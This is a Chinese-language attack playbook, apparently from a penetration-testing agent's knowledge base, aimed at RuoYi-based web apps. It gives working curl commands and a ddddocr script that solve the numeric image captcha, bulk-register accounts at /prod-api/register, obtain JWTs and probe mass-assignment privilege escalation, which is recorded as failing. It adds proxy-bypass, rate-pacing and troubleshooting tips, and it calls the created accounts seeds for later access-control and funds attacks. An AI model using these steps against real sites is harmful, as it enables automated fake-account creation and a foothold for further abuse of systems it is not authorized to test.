# /prod-api/register 零凭据批量造号（4 位图形码 ddddocr 可过）+ 参数绑定越界阴性

## 0. 适用面与前提
- RuoYi/若依 前后端分离站，注册端点在 Spring Security 白名单内：`POST /prod-api/register`。
- 图形码 `GET /prod-api/captchaImage` 返回 `{"img":"<base64>","uuid":"..."}`，
  **响应里没有 `captchaEnabled` 键 ⇒ 默认开启**，image 是 4 位纯数字、无干扰线，ddddocr 稳定命中。
- 必须 `curl --noproxy '*'` / `requests(trust_env=False)` 直连（平台代理对该类站点 TLS 断链 → 全阴性假结论）。

## 1. 取验证码 → 识别 → 注册（单账号）
```bash
H='https://<HOST>'
# ① 取图（uuid 是注册时的一次性凭据，与图成对）
curl -sk --noproxy '*' "$H/prod-api/captchaImage"
#  {"msg":"操作成功","img":"<base64 4位数字>","code":200,"uuid":"<32hex>"}
# ② OCR（python3 + ddddocr，1.6.x 实测）
python3 - <<'PY'
import ddddocr, base64
print(ddddocr.DdddOcr(show_ad=False).classification(base64.b64decode(open('img.b64','rb').read())))
PY
# ③ 注册（JSON）
curl -sk --noproxy '*' -X POST "$H/prod-api/register" -H 'Content-Type: application/json' -d '{
  "phone":"15000183850","code":"<ocr>","uuid":"<上一步 uuid>",
  "password":"Test123456","inviteCode":"402986"}'
#  命中：200 / 45B {"code":200,"msg":"操作成功","data":null}
```
注册即落库、无需激活/审核，可立刻登录换 JWT 作后续越权/资金面验证的种子账号：
```bash
curl -sk --noproxy '*' -X POST "$H/prod-api/login" -H 'Content-Type: application/json' \
  -d '{"phone":"15000183850","password":"Test123456"}'
#  200 / 227B，data = 184B HS512 JWT
curl -sk --noproxy '*' -H "Authorization: Bearer <JWT>" "$H/prod-api/user/detail"
#  200 / 192B {"id":61255,"phone":"...","inviteCode":"...","level":0,"mute":0,"honor":null,"idCard":null}
```

## 2. 判据（"真的落库了"而不是接口假成功）
- 注册返回 `{"code":200,"msg":"操作成功"}`。
- 同号可立刻登录拿到 JWT，且 `/user/detail` 回显该手机号 ⇒ 写入真实生效。
- 若能用 Druid 计数差分（见 Druid 条目）更硬：`INSERT INTO user` / `INSERT INTO user_account` 的
  EffectedRowCount 各 +1。
- 阴性对照（证明请求真进了业务层）：`form-urlencoded` → 51B「请求参数传递类型错误，请联系管理员」；
  缺 inviteCode → 42B「邀请码不能为空」；code 过期 → 51B「验证码已过期」。
  三类差异响应说明是逐字段解析，不是统一拦截。

## 3. 参数绑定越界：阴性（本类站点常见，别重复试）
一次性把特权字段全塞进 body：
```bash
curl -sk --noproxy '*' -X POST "$H/prod-api/register" -H 'Content-Type: application/json' -d '{
  "phone":"15054817230","code":"<ocr>","uuid":"<uuid>","password":"Test123456",
  "inviteCode":"402986","level":9,"honor":999,"mute":1,
  "id_card":"110101199001011234","superInviteCode":"SUPER9","name":"hvtest"}'
#  → 仍 200 / 45B "操作成功"
```
读回全被静默丢弃：
```bash
# /user/detail → {"id":61256,...,"superInviteCode":null,"honor":null,"level":0,"mute":0,"idCard":null,"chatAdmin":9}
```
判定依据：服务端按**固定 8 列 DTO** 组装 INSERT —
`INSERT INTO user (phone,password,pid,invite_code,parent_invite_code,ip,level,create_time) VALUES (?,?,?,?,?,?,?,?)`
— 列清单里**没有 id**，也没有 honor/mute/id_card/super_invite_code；且无任何 `UPDATE user`。
两次成功注册 id=61255、61256 连续自增 ⇒ **id 不可指定，不能覆盖既有会员**。

## 4. 危害与边界
- 成立：零凭据、零成本、可程序化批量造号（图形码可 OCR），造出的账号立即具备完整会员身份
  （含 inviteCode），是后续访问控制验证 / 资金面验证的种子账号发生器。
- 不成立（已证否，不要再花请求）：mass assignment 提权（level/honor/mute/id_card/superInviteCode 全被丢弃）、
  指定 id 覆盖既有会员。
- 速率：注册是写操作，单入口 ≤50 次 / ≤5 分钟；OCR 命中率不足时重取图，不要死磕单张。

## 5. 失败常见原因
1. 走了代理 → TLS 断链，全 000/空回。必须 `--noproxy '*'`。
2. uuid 与 code 不配对（跨请求复用）→ 验证码错误/已过期。
3. 用 form-urlencoded 提交 → 「请求参数传递类型错误」，看起来像"接口被禁"其实是类型门。
4. inviteCode 必填且需真实存在的邀请码（从站内注册页链接 / 分享页取，别瞎填）。
5. 手机号已被注册 → 回「手机号已存在」类文案（此时换号，不是接口失效）。